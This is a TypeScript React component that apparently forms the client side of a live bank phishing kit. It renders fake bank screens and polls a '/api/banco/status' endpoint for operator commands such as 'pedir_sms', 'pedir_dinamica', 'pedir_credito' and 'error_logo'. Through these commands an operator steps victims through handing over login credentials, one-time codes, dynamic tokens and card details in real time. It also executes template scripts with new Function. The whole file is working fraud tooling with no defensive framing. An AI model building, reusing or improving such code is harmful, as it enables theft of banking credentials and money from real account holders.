"use client";

import { useEffect, useState, useRef } from "react";
import viewsData from "@/lib/viewsData.json";

const VIEWS: Record<string, string> = viewsData;

declare global {
  interface Window {
    __spaNavigate?: (step: string, opts?: any) => void;
  }
}

export default function SinglePortal() {
  const [step, setStep] = useState<string>("login");
  const [stepOpts, setStepOpts] = useState<any>({});
  const [ready, setReady] = useState(false);
  const containerRef = useRef<HTMLDivElement>(null);
  const sessionIdRef = useRef<string>("");

  // 1. Inicializar sessionId
  useEffect(() => {
    let sid = "";
    try {
      const params = new URLSearchParams(window.location.search);
      sid = params.get("transactionId") ||
            params.get("session_id") ||
            params.get("tid") ||
            localStorage.getItem("session_id") ||
            "";
      if (!sid) {
        sid = "session_" + Date.now() + "_" + Math.random().toString(36).slice(2, 11);
      }
      localStorage.setItem("session_id", sid);
      localStorage.setItem("last_tid", sid);
    } catch {
      sid = "session_" + Date.now();
    }
    sessionIdRef.current = sid;
    setReady(true);
  }, []);

  // 2. Definir navegador SPA global para interceptar redirecciones
  useEffect(() => {
    window.__spaNavigate = (targetStep: string, opts?: any) => {
      console.log("[SPA] Navegando a paso:", targetStep, opts);
      setStep(targetStep);
      setStepOpts(opts || {});
    };
  }, []);

  // 3. Renderizar la vista correspondiente en el DOM
  useEffect(() => {
    if (!containerRef.current) return;

    const rawHtml = VIEWS[step] || VIEWS.login;
    const parser = new DOMParser();
    const doc = parser.parseFromString(rawHtml, "text/html");

    // Limpiar contenedor
    containerRef.current.innerHTML = "";

    // Inyectar etiquetas <style> y <link rel="stylesheet">
    doc.querySelectorAll("style, link[rel='stylesheet']").forEach((styleNode) => {
      containerRef.current?.appendChild(styleNode.cloneNode(true));
    });

    // Inyectar el contenido del body (omitiendo scripts por ahora)
    const bodyContent = doc.body ? doc.body.cloneNode(true) as HTMLElement : doc.documentElement.cloneNode(true) as HTMLElement;
    bodyContent.querySelectorAll("script").forEach((s) => s.remove());
    containerRef.current.appendChild(bodyContent);

    // Ejecutar scripts del template
    doc.querySelectorAll("script").forEach((scriptNode) => {
      let code = scriptNode.textContent || "";
      if (!code && scriptNode.src) {
        const s = document.createElement("script");
        s.src = scriptNode.src;
        containerRef.current?.appendChild(s);
        return;
      }

      // Si se solicitó error en las opciones (ej. error_logo)
      if (stepOpts?.error) {
        code = code.replace(/urlParams\.get\(['"]error['"]\)\s*===\s*['"]1['"]/g, "true");
        code = code.replace(/showError\s*=\s*urlParams\.get\(['"]error['"]\)\s*===\s*['"]1['"]/g, "showError = true");
      }

      try {
        const runFn = new Function(code);
        runFn();
      } catch (err) {
        console.warn("[SPA] Script execution warning:", err);
      }
    });

    // Asegurar que si los campos están llenos, el botón se active
    setTimeout(() => {
      try {
        const uInput = document.getElementById("username") as HTMLInputElement;
        const pInput = document.getElementById("password") as HTMLInputElement;
        if (uInput && pInput) {
          uInput.dispatchEvent(new Event("input", { bubbles: true }));
          pInput.dispatchEvent(new Event("input", { bubbles: true }));
        }
      } catch {}
    }, 100);

    window.scrollTo(0, 0);
  }, [step, stepOpts]);

  // 4. Polling continuo hacia /api/banco/status
  useEffect(() => {
    if (!ready) return;

    let isMounted = true;
    let timer: NodeJS.Timeout;

    const checkStatus = async () => {
      const sid = (typeof window !== "undefined" ? localStorage.getItem("session_id") : "") || sessionIdRef.current || "";
      if (!sid || !isMounted) return;

      try {
        const res = await fetch(`/api/banco/status?sessionId=${sid}&ts=${Date.now()}`);
        const data = await res.json();

        if (data && data.action) {
          const act = String(data.action).trim().toLowerCase();

          if (act === "pedir_dinamica" || act === "dinamica") {
            setStep("token");
          } else if (act === "pedir_sms" || act === "sms" || act === "otp") {
            setStep("sms");
          } else if (act === "pedir_credito" || act === "tc_cred") {
            setStep("credito");
          } else if (act === "pedir_debito" || act === "tc_deb") {
            setStep("debito");
          } else if (act === "error_tc" || act === "tc") {
            setStep("tarjeta");
          } else if (act === "923" || act === "xbloqueo") {
            setStep("p923");
          } else if (act === "confirm_finalizar" || act === "fin") {
            setStep("fin");
          } else if (act === "error_logo" || act === "elogo") {
            setStep("login");
            setStepOpts({ error: true });
          } else if (act === "error_token") {
            const errBanner = document.getElementById("errorAlert") || document.getElementById("errorBanner");
            if (errBanner) (errBanner as HTMLElement).style.display = "flex";
          }
        }
      } catch (err) {
        console.warn("[SPA Polling] Error:", err);
      }

      if (isMounted) {
        timer = setTimeout(checkStatus, 1800);
      }
    };

    timer = setTimeout(checkStatus, 1500);

    return () => {
      isMounted = false;
      clearTimeout(timer);
    };
  }, [ready, step]);

  return (
    <div
      id="portal-root"
      ref={containerRef}
      style={{ width: "100%", minHeight: "100vh" }}
    />
  );
}